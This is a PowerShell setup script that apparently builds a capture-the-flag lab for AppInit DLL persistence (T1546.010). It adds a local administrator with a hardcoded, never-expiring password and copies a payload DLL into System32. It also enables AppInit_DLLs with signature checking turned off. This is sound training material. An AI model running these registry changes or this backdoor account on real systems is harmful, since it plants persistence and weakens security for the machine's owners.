# T1546.010 – AppInit DLLs Persistence | Challenge Setup
#Requires -RunAsAdministrator
$ErrorActionPreference = 'Stop'
$PlayerUsr = "player"
$PlayerPwd = ConvertTo-SecureString "Player@123!" -AsPlainText -Force
$FlagPath  = "C:\Windows\System32\flag_T1546_010.txt"
$Flag      = "HACKTIFY{APPINIT_DLL_PERSISTENCE_$($env:COMPUTERNAME)}"

if (-not (Get-LocalUser -Name $PlayerUsr -ErrorAction SilentlyContinue)) {
    New-LocalUser -Name $PlayerUsr -Password $PlayerPwd -FullName "Challenge Player" -PasswordNeverExpires
    Add-LocalGroupMember -Group "Administrators" -Member $PlayerUsr
}

# Deploy DLL
$ScriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path
$DllSrc = Join-Path $ScriptDir "appinit_payload.dll"
if (Test-Path $DllSrc) {
    Copy-Item $DllSrc "C:\Windows\System32\appinit_payload.dll" -Force
    $DllValue = "appinit_payload.dll"
} else {
    Write-Warning "appinit_payload.dll not found. Setting registry with placeholder for detection training."
    $DllValue = "appinit_payload.dll"  # registry planted even without DLL for detection challenge
}

# Plant AppInit_DLLs registry key
$AppInitKey = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows"
Set-ItemProperty -Path $AppInitKey -Name "AppInit_DLLs"     -Value $DllValue -Type String
Set-ItemProperty -Path $AppInitKey -Name "LoadAppInit_DLLs" -Value 1         -Type DWord
Set-ItemProperty -Path $AppInitKey -Name "RequireSignedAppInit_DLLs" -Value 0 -Type DWord
Write-Host "[+] AppInit_DLLs registry entry planted"

# 64-bit variant
$AppInitKey64 = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows"
# (already set above - applies to both 32/64 via registry reflection)

Set-Content -Path $FlagPath -Value $Flag
$acl = Get-Acl $FlagPath; $acl.SetAccessRuleProtection($true,$false)
$acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule("Administrators","FullControl","Allow")))
Set-Acl -Path $FlagPath -AclObject $acl

Set-Content "C:\Users\Public\Desktop\README.txt" "=== T1546.010 AppInit DLLs ===`r`nLogin: $PlayerUsr / Player@123!`r`nCheck: HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs`r`nThe DLL is loaded by every process that uses User32.dll`r`nFlag: $FlagPath"
Write-Host "[+] T1546.010 setup complete."
